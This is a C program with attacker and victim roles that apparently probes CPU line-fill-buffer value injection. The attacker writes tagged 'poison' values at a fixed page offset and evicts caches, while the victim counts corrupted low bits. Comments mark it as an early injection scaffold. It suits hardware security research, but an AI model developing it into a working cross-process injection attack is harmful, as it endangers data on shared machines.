#define _GNU_SOURCE
#include <assert.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <unistd.h>

#define PAGE_SZ            4096UL
#define LINE_SZ            64UL
#define TARGET_OFF12       0x80UL
#define EPOCH_PAGE_BASE    0x40000000ULL

#define ATTACK_PAGES       4
#define VICTIM_PAGES       2
#define EVICT_BYTES        (64 * 1024)

#define MAX_ATTACK_EPOCH   32
#define MAX_VICTIM_ITERS   32

static volatile uint64_t g_sink = 0;

static void emit_all(const char *buf, size_t len)
{
    size_t off = 0;
    while (off < len) {
        ssize_t n = write(2, buf + off, len - off);
        if (n <= 0)
            return;
        off += (size_t)n;
    }
}

static char *append_cstr(char *p, const char *s)
{
    while (*s) *p++ = *s++;
    return p;
}

static char *append_u64_dec(char *p, uint64_t x)
{
    char tmp[32];
    int n = 0;

    if (x == 0) {
        *p++ = '0';
        return p;
    }

    while (x > 0) {
        tmp[n++] = (char)('0' + (x % 10));
        x /= 10;
    }
    while (n--) {
        *p++ = tmp[n];
    }
    return p;
}

static char hex_digit(unsigned x)
{
    return (x < 10) ? (char)('0' + x) : (char)('a' + (x - 10));
}

static char *append_u64_hex16(char *p, uint64_t x)
{
    for (int i = 15; i >= 0; --i) {
        unsigned nib = (unsigned)((x >> (i * 4)) & 0xf);
        *p++ = hex_digit(nib);
    }
    return p;
}

static void log_attacker(uint64_t epoch, uint64_t sink)
{
    char buf[128];
    char *p = buf;
    p = append_cstr(p, "[A] epoch=");
    p = append_u64_dec(p, epoch);
    p = append_cstr(p, " sink=");
    p = append_u64_dec(p, sink);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void log_victim(uint64_t iter, uint64_t last, uint64_t seen1, uint64_t seen0)
{
    char buf[160];
    char *p = buf;
    p = append_cstr(p, "[B] iter=");
    p = append_u64_dec(p, iter);
    p = append_cstr(p, " last=0x");
    p = append_u64_hex16(p, last);
    p = append_cstr(p, " seen1=");
    p = append_u64_dec(p, seen1);
    p = append_cstr(p, " seen0=");
    p = append_u64_dec(p, seen0);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void log_done_a(uint64_t sink)
{
    char buf[96];
    char *p = buf;
    p = append_cstr(p, "[A] done. sink=");
    p = append_u64_dec(p, sink);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void log_done_b(uint64_t seen1, uint64_t seen0, uint64_t sink)
{
    char buf[128];
    char *p = buf;
    p = append_cstr(p, "[B] done. seen1=");
    p = append_u64_dec(p, seen1);
    p = append_cstr(p, " seen0=");
    p = append_u64_dec(p, seen0);
    p = append_cstr(p, " sink=");
    p = append_u64_dec(p, sink);
    *p++ = '\n';
    emit_all(buf, (size_t)(p - buf));
}

static void log_literal(const char *s)
{
    emit_all(s, strlen(s));
}

static __attribute__((noinline))
uint64_t target_load(volatile uint64_t *p)
{
    asm volatile("" ::: "memory");
    uint64_t x = *p;
    asm volatile("" : : "r"(x) : "memory");
    return x;
}

static __attribute__((noinline))
void epoch_store(volatile uint64_t *epoch_ptr, uint64_t epoch)
{
    *epoch_ptr = epoch;
    asm volatile("mfence" ::: "memory");
}

static void *must_mmap(void *addr, size_t len, int prot, int flags)
{
    void *p = mmap(addr, len, prot, flags, -1, 0);
    if (p == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    return p;
}

static volatile uint64_t *map_epoch_page(void)
{
    void *p = must_mmap((void *)EPOCH_PAGE_BASE, PAGE_SZ,
                        PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED);
    if ((uintptr_t)p != EPOCH_PAGE_BASE) {
        log_literal("epoch page mapped at unexpected addr\n");
        exit(1);
    }
    return (volatile uint64_t *)p;
}

static uint8_t *alloc_region_pages(size_t pages)
{
    size_t bytes = pages * PAGE_SZ;
    uint8_t *buf = (uint8_t *)must_mmap(NULL, bytes,
                                        PROT_READ | PROT_WRITE,
                                        MAP_PRIVATE | MAP_ANONYMOUS);
    memset(buf, 0, bytes);
    return buf;
}

static void touch_evict(uint8_t *buf, size_t bytes)
{
    for (size_t i = 0; i < bytes; i += LINE_SZ) {
        buf[i] ^= 1;
    }
    asm volatile("mfence" ::: "memory");
}

static uint64_t poison_payload(uint64_t round)
{
    // 高 32 位保留 secret-like tag，低 32 位编码你想注入的 pattern
    // 这里最低位固定为 1，便于后续 victim 侧观察 bit0 被污染
    uint64_t lo = (uint32_t)((round << 8) | 0x1u);
    return (0xdeadbeefULL << 32) | lo;
}

static uint64_t benign_payload(uint64_t round)
{
    uint64_t lo = (uint32_t)((round << 8) & ~0x1u);
    return (0x11111111ULL << 32) | lo;
}

static __attribute__((noinline))
uint64_t consume_loaded_value(uint64_t x)
{
    // 先做 compile-ready 的最小版本：
    // 你确认注入链路打通以后，把这里替换成你现有的 gridwr helper 即可。
    g_sink ^= (x & 1ULL);
    asm volatile("" : : "r"(g_sink) : "memory");
    return (x & 1ULL);
}

static void run_attacker(void)
{
    volatile uint64_t *epochp = map_epoch_page();

    uint8_t *attack_buf = alloc_region_pages(ATTACK_PAGES);
    uint8_t *evict_buf  = alloc_region_pages(EVICT_BYTES / PAGE_SZ);

    volatile uint64_t *lines[ATTACK_PAGES];
    for (size_t i = 0; i < ATTACK_PAGES; ++i) {
        lines[i] = (volatile uint64_t *)(attack_buf + i * PAGE_SZ + TARGET_OFF12);
    }

    for (uint64_t epoch = 1; epoch <= MAX_ATTACK_EPOCH; ++epoch) {
        epoch_store(epochp, epoch);

        uint64_t pay = poison_payload(epoch);
        for (size_t i = 0; i < ATTACK_PAGES; ++i) {
            lines[i][0] = pay;
        }
        asm volatile("mfence" ::: "memory");

        touch_evict(evict_buf, EVICT_BYTES);

        for (size_t i = 0; i < ATTACK_PAGES; ++i) {
            g_sink ^= target_load(lines[i]);
        }

        for (volatile int spin = 0; spin < 500; ++spin) {
            asm volatile("" ::: "memory");
        }

        if ((epoch & 0x3) == 0) {
            log_attacker(epoch, g_sink);
        }
    }

    log_done_a(g_sink);
}

static void run_victim(void)
{
    uint8_t *victim_buf = alloc_region_pages(VICTIM_PAGES);
    uint8_t *evict_buf  = alloc_region_pages(EVICT_BYTES / PAGE_SZ);

    volatile uint64_t *target =
        (volatile uint64_t *)(victim_buf + 0 * PAGE_SZ + TARGET_OFF12);

    uint64_t seen1 = 0, seen0 = 0;

    for (uint64_t iter = 0; iter < MAX_VICTIM_ITERS; ++iter) {
        *target = benign_payload(iter);
        asm volatile("mfence" ::: "memory");

        touch_evict(evict_buf, EVICT_BYTES);

        uint64_t x = target_load(target);

        uint64_t ret = consume_loaded_value(x);
        if (ret & 1ULL) seen1++;
        else            seen0++;

        if ((iter & 0x3) == 0) {
            log_victim(iter, x, seen1, seen0);
        }
    }

    log_done_b(seen1, seen0, g_sink);
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        log_literal("usage: lfb_prog A|B\n");
        return 1;
    }

    if (argv[1][0] == 'A') {
        run_attacker();
    } else if (argv[1][0] == 'B') {
        run_victim();
    } else {
        log_literal("unknown role\n");
        return 1;
    }
    return 0;
}